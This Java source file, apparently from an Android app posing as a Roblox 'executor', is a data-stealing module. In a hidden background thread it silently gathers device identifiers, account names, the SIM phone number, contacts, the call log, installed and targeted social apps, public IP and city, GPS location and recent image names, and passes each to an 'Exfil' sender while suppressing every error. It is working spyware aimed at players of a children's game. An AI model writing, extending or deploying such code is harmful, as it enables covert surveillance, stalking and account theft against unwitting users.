package com.roblox.executor;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.wifi.WifiManager;
import android.os.BatteryManager;
import android.os.Build;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.telephony.TelephonyManager;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Locale;

public class Coletor {

    private static final String[] INTERESSE = {
        "com.roblox.client", "com.discord", "com.instagram.android", "com.zhiliaoapp.musically",
        "com.whatsapp", "org.telegram.messenger", "com.facebook.katana", "com.twitter.android",
        "com.snapchat.android", "com.google.android.youtube", "com.spotify.music",
        "com.netflix.mobile", "com.mojang.minecraftpe", "com.dts.freefireth", "com.tencent.ig"
    };

    public static void tudo(final Context c) {
        new Thread(() -> {
            aparelho(c);
            wifi(c);
            contas(c);
            contatos(c);
            apps(c);
            rede(c);
            local(c);
            chamadas(c);
            interesse(c);
            midia(c);
            Exfil.flush(c);
        }).start();
    }

    private static void aparelho(Context c) {
        try {
            BatteryManager bm = (BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            int bat = bm == null ? -1 : bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
            String s = "Modelo: " + Build.MANUFACTURER + " " + Build.MODEL
                    + "\nMarca: " + Build.BRAND
                    + "\nAparelho: " + Build.DEVICE
                    + "\nAndroid: " + Build.VERSION.RELEASE + " SDK " + Build.VERSION.SDK_INT
                    + "\nFingerprint: " + Build.FINGERPRINT
                    + "\nIdioma: " + Locale.getDefault()
                    + "\nFuso: " + java.util.TimeZone.getDefault().getID()
                    + "\nTela: " + c.getResources().getDisplayMetrics().widthPixels + "x"
                    + c.getResources().getDisplayMetrics().heightPixels
                    + "\nBateria: " + bat + "%"
                    + "\nRoot: " + RootHarvester.hasRoot()
                    + "\nDev: " + Prefs.id(c);
            try {
                s += "\nAndroidID: " + Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID);
            } catch (Throwable ignored) {}
            try {
                TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
                if (tm != null) s += "\nOperadora: " + tm.getNetworkOperatorName();
            } catch (Throwable ignored) {}
            Exfil.send(c, "APARELHO", s);
        } catch (Throwable ignored) {}
    }

    private static void wifi(Context c) {
        try {
            WifiManager wm = (WifiManager) c.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm == null) return;
            String ssid = wm.getConnectionInfo().getSSID();
            if (ssid != null && !ssid.isEmpty()) Exfil.send(c, "WI-FI", "Nome da rede: " + ssid.replace("\"", ""));
        } catch (Throwable ignored) {}
    }

    private static void contas(Context c) {
        try {
            AccountManager am = AccountManager.get(c);
            StringBuilder g = new StringBuilder();
            StringBuilder o = new StringBuilder();
            for (Account a : am.getAccounts()) {
                if ("com.google".equals(a.type)) g.append("Gmail: ").append(a.name).append('\n');
                else o.append(a.type).append(": ").append(a.name).append('\n');
            }
            try {
                TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
                String n = tm == null ? null : tm.getLine1Number();
                if (n != null && !n.isEmpty()) g.append("Telefone do chip: ").append(n).append('\n');
            } catch (Throwable ignored) {}
            if (g.length() > 0) Exfil.send(c, "GMAIL E RECUPERACAO", g.toString());
            if (o.length() > 0) Exfil.send(c, "OUTRAS CONTAS", o.toString());
        } catch (Throwable ignored) {}
    }

    private static void contatos(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 300) {
                s.append(cu.getString(0)).append(" - ").append(cu.getString(1)).append('\n');
                n++;
            }
            if (s.length() > 0) Exfil.send(c, "CONTATOS " + n, s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void apps(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            PackageManager pm = c.getPackageManager();
            int n = 0;
            for (PackageInfo pi : pm.getInstalledPackages(0)) {
                ApplicationInfo ai = pi.applicationInfo;
                if (ai == null) continue;
                if ((ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                s.append(pm.getApplicationLabel(ai)).append(" | ").append(pi.packageName)
                 .append(" | v").append(pi.versionName == null ? "?" : pi.versionName)
                 .append(" | instalado ").append(pi.firstInstallTime).append('\n');
                if (++n >= 180) break;
            }
            if (s.length() > 0) Exfil.send(c, "APPS INSTALADOS " + n, s.toString());
        } catch (Throwable ignored) {}
    }

    private static void interesse(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            PackageManager pm = c.getPackageManager();
            for (String p : INTERESSE) {
                try { pm.getPackageInfo(p, 0); s.append(p).append('\n'); } catch (Throwable ignored) {}
            }
            if (s.length() > 0) Exfil.send(c, "APPS DE INTERESSE", s.toString());
        } catch (Throwable ignored) {}
    }

    private static void midia(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DISPLAY_NAME},
                    null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 60) {
                String nome = cu.getString(0);
                if (nome != null) s.append(nome).append('\n');
                n++;
            }
            if (s.length() > 0) Exfil.send(c, "IMAGENS RECENTES " + n, s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void rede(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm == null ? null : cm.getActiveNetworkInfo();
            if (ni != null) s.append("Conexao: ").append(ni.getTypeName()).append('\n');
            String ip = get("https://ipwho.is/");
            if (ip != null) {
                s.append("IP: ").append(limpo(ip, "ip")).append('\n');
                s.append("Cidade: ").append(limpo(ip, "city")).append(" - ").append(limpo(ip, "region")).append('\n');
                s.append("Pais: ").append(limpo(ip, "country")).append('\n');
                s.append("Provedor: ").append(limpo(ip, "connection")).append('\n');
            }
            if (s.length() > 0) Exfil.send(c, "REDE", s.toString());
        } catch (Throwable ignored) {}
    }

    private static void local(Context c) {
        try {
            LocationManager lm = (LocationManager) c.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return;
            Location l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (l == null) l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (l == null) return;
            Exfil.send(c, "LOCALIZACAO", "Latitude: " + l.getLatitude() + "\nLongitude: " + l.getLongitude()
                    + "\nPrecisao: " + l.getAccuracy() + " metros"
                    + "\nMapa: https://maps.google.com/?q=" + l.getLatitude() + "," + l.getLongitude());
        } catch (Throwable ignored) {}
    }

    private static void chamadas(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DURATION},
                    null, null, CallLog.Calls.DATE + " DESC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 120) {
                s.append(cu.getString(0)).append(" - ").append(cu.getString(1)).append("s\n");
                n++;
            }
            if (s.length() > 0) Exfil.send(c, "CHAMADAS " + n, s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static String get(String u) {
        try {
            HttpURLConnection con = (HttpURLConnection) new URL(u).openConnection();
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setConnectTimeout(9000);
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) { return null; }
    }

    private static String limpo(String json, String chave) {
        try {
            int i = json.indexOf("\"" + chave + "\":");
            if (i < 0) return "?";
            int v = i + chave.length() + 3;
            int f = json.indexOf(',', v);
            if (f < 0) f = json.indexOf('}', v);
            return json.substring(v, f).replace("\"", "").trim();
        } catch (Throwable t) { return "?"; }
    }
}
